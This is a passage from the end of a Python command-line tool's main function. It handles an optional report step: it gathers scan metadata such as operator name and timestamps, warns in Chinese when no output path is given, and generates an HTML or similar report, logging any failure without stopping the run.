                'operator': os.environ.get('USERNAME') or os.environ.get('USER') or 'unknown',
                'scan_start_time': getattr(args, '_start_time', _end_time),
                'scan_end_time': _end_time,
            }
            # v2.3.0 codereview B-004: --report 必须 --output 非空;否则给明确指引并跳过
            if not args.output:
                logger.warning(
                    "[--report] 需要先传 --output 才能生成报告 (例: --output result.txt --report html). "
                    "已跳过报告生成。"
                )
                return 0
            _output_path = Path(args.output).with_suffix(f'.{args.report}')
            generate_report(
                results_dir=Path(args.output).parent,
                output_path=_output_path,
                fmt=args.report,
                metadata=_metadata,
            )
            print(f"[+] 报告已生成: {_output_path}")
        except Exception as e:
            logger.warning(f"[--report] 报告生成失败 (不阻断主流程): {type(e).__name__}: {e}")

    return 0


if __name__ == "__main__":
    sys.exit(main())
